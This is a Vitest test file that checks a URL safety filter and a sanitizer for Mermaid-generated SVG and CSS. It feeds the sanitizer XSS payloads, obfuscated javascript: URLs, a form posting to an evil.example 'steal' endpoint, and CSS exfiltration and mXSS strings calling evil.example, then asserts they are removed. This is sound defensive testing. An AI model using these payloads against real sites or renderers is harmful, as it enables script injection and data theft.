import { describe, expect, it, vi } from 'vitest';
// jsdom is an existing test dependency without bundled TypeScript declarations.
const { JSDOM } = require('jsdom') as { JSDOM: new (html: string) => { window: Window & typeof globalThis & { close(): void } } };

vi.mock('react-native', () => ({
    Linking: { openURL: vi.fn() },
    Platform: { OS: 'web' },
}));
vi.mock('./isTauri', () => ({
    isTauri: () => false,
}));

import { isSafeExternalUrl } from './openExternalUrl';
import { sanitizeMermaidCss, sanitizeMermaidSvg } from '../components/markdown/sanitizeMermaidSvg';

describe('isSafeExternalUrl', () => {
    it('allows standard http, https, and mailto URLs', () => {
        expect(isSafeExternalUrl('https://github.com/MoeAisaka/yulor')).toBe(true);
        expect(isSafeExternalUrl('http://localhost:3000/docs')).toBe(true);
        expect(isSafeExternalUrl('mailto:security@example.com')).toBe(true);
    });

    it('rejects javascript, file, data, vbscript, and custom OS protocol handlers', () => {
        expect(isSafeExternalUrl('javascript:alert(1)')).toBe(false);
        expect(isSafeExternalUrl('  JAVASCRIPT:void(0)')).toBe(false);
        expect(isSafeExternalUrl('file:///etc/passwd')).toBe(false);
        expect(isSafeExternalUrl('data:text/html,<script>alert(1)</script>')).toBe(false);
        expect(isSafeExternalUrl('vbscript:msgbox(1)')).toBe(false);
        expect(isSafeExternalUrl('smb://attacker.invalid/share/payload')).toBe(false);
        expect(isSafeExternalUrl('not-a-url')).toBe(false);
        expect(isSafeExternalUrl('')).toBe(false);
    });
});

describe('sanitizeMermaidSvg', () => {
    const runCases = (mode: 'ssr' | 'dom') => {
        const exec = (svg: string) => {
            if (mode === 'ssr') return sanitizeMermaidSvg(svg);
            const dom = new JSDOM('<!doctype html><html><body></body></html>');
            vi.stubGlobal('document', dom.window.document);
            try {
                return sanitizeMermaidSvg(svg);
            } finally {
                vi.unstubAllGlobals();
                dom.window.close();
            }
        };

        it(`[${mode}] strips scripts, iframes, SMIL animation, forms, inline handlers, and control-char obfuscated URLs`, () => {
            const dirty = [
                '<svg xmlns="http://www.w3.org/2000/svg">',
                '<script>alert(document.cookie)</script>',
                '<iframe src="https://evil.example"></iframe>',
                '<animate attributeName="href" to="javascript:alert(1)"/>',
                '<set attributeName="onmouseover" to="alert(1)"/>',
                '<animateTransform attributeName="transform" type="rotate"/>',
                '<animateMotion path="M0,0 L10,10"/>',
                '<form action="https://evil.example/steal"><input name="x"/><button>Go</button></form>',
                '<g onclick="fetch(\'https://evil.example\')"><a href="java\t\n\u0000script:alert(1)"><text>Click</text></a></g>',
                '<a href="&#106;&#97;vascript:alert(3)"><text>Entity</text></a>',
                '<a xlink:href="data:text/html;base64,PHNjcmlwdD4="><rect width="10" height="10" onload="alert(2)"/></a>',
                '<a href="https://example.com/docs"><text>Docs</text></a>',
                '<use xlink:href="https://evil.example/payload.svg#p"/>',
                '<use href="#local-marker"/>',
                '<foreignObject><div><script>alert(9)</script><span onclick="evil()">Node Label</span></div></foreignObject>',
                '<rect width="100" height="40" fill="#2563eb"/>',
                '</svg>',
            ].join('');

            const clean = exec(dirty);
            expect(clean).not.toContain('<script');
            expect(clean).not.toContain('<iframe');
            expect(clean).not.toContain('<animate');
            expect(clean).not.toContain('<set');
            expect(clean).not.toContain('<form');
            expect(clean).not.toContain('<input');
            expect(clean).not.toContain('<button');
            expect(clean).not.toContain('onclick');
            expect(clean).not.toContain('onload');
            expect(clean).not.toContain('javascript:');
            expect(clean).not.toContain('data:text/html');
            expect(clean).not.toContain('evil.example');
            expect(clean).toContain('fill="#2563eb"');
            expect(clean).toContain('Click');
            expect(clean).toContain('https://example.com/docs');
            expect(clean).toContain('#local-marker');
            expect(clean).toContain('Node Label');

            // Nested tag smuggling never reconstructs a <script> element.
            const nestedClean = exec('<svg><scr<script>ipt>alert(2)</script></svg>');
            expect(nestedClean).not.toContain('<script');

            // HTML `/` attribute separators never smuggle event handlers or unsafe URLs.
            const slashClean = exec('<svg/onload=alert(1)><img/src=x/onerror=alert(2)><a/href="https://example.com/ok"><text>Ok</text></a></svg>');
            expect(slashClean).not.toContain('onload');
            expect(slashClean).not.toContain('onerror');
            expect(slashClean).not.toContain('src=x');
            expect(slashClean).toContain('https://example.com/ok');
        });

        it(`[${mode}] preserves Mermaid style colors, child combinators, and #marker urls while blocking CSS exfiltration and mXSS`, () => {
            const dirty = [
                '<svg xmlns="http://www.w3.org/2000/svg">',
                '<style>',
                '@import url("https://evil.example/a.css");',
                '@font-face { font-family: leak; src: url("https://evil.example/f.woff2"); }',
                '#mermaid-diag-1 > .node rect { fill: #2563eb; stroke: #1e40af; }',
                '.edge { marker-end: url(#mermaid-diag-1_pointEnd); background: \\75 rl("https://evil.example/track"); }',
                '.legacy { width: expression(alert(1)); -moz-binding: url("https://evil.example/xbl"); behavior: url("x.htc"); }',
                '.mxss { content: "\\3c /style\\3e \\3c img src=x onerror=alert(1)\\3e "; }',
                '</style>',
                '<path style="stroke:#10b981;background:url(https://evil.example/bg);marker-end:url(#arrow-1)" d="M0 0 L10 10"/>',
                '</svg>',
            ].join('');

            const clean = exec(dirty);
            expect(clean).toContain('fill: #2563eb');
            expect(clean).toContain('url(#mermaid-diag-1_pointEnd)');
            expect(clean).toContain('stroke:#10b981');
            expect(clean).toContain('url(#arrow-1)');
            expect(clean).not.toContain('@import');
            expect(clean).not.toContain('@font-face');
            expect(clean).not.toContain('evil.example');
            expect(clean).not.toContain('expression(');
            expect(clean).not.toContain('-moz-binding');
            expect(clean).not.toContain('behavior:');
            expect(clean).not.toContain('<img');
            expect(clean).not.toContain('</style><img');

            // Re-parse in an HTML5 DOM to prove zero mXSS breakout and intact CSS child combinators.
            const verifyDom = new JSDOM(`<!doctype html><html><body><div>${clean}</div></body></html>`);
            try {
                const doc = verifyDom.window.document;
                expect(doc.querySelectorAll('img, script, iframe')).toHaveLength(0);
                const styleText = doc.querySelector('style')?.textContent ?? '';
                expect(styleText).toContain('#mermaid-diag-1 > .node rect');
                expect(styleText).toContain('fill: #2563eb');
            } finally {
                verifyDom.window.close();
            }
        });
    };

    runCases('ssr');
    runCases('dom');

    it('neutralizes comment-split and escape-obfuscated CSS payloads directly', () => {
        const cleaned = sanitizeMermaidCss('@im/**/port "https://evil.example/x.css"; .a { background: u/**/rl(javascript:alert(1)); fill: #0ea5e9; }');
        expect(cleaned).not.toContain('@import');
        expect(cleaned).not.toContain('evil.example');
        expect(cleaned).not.toContain('javascript:');
        expect(cleaned).toContain('fill: #0ea5e9');
    });
});
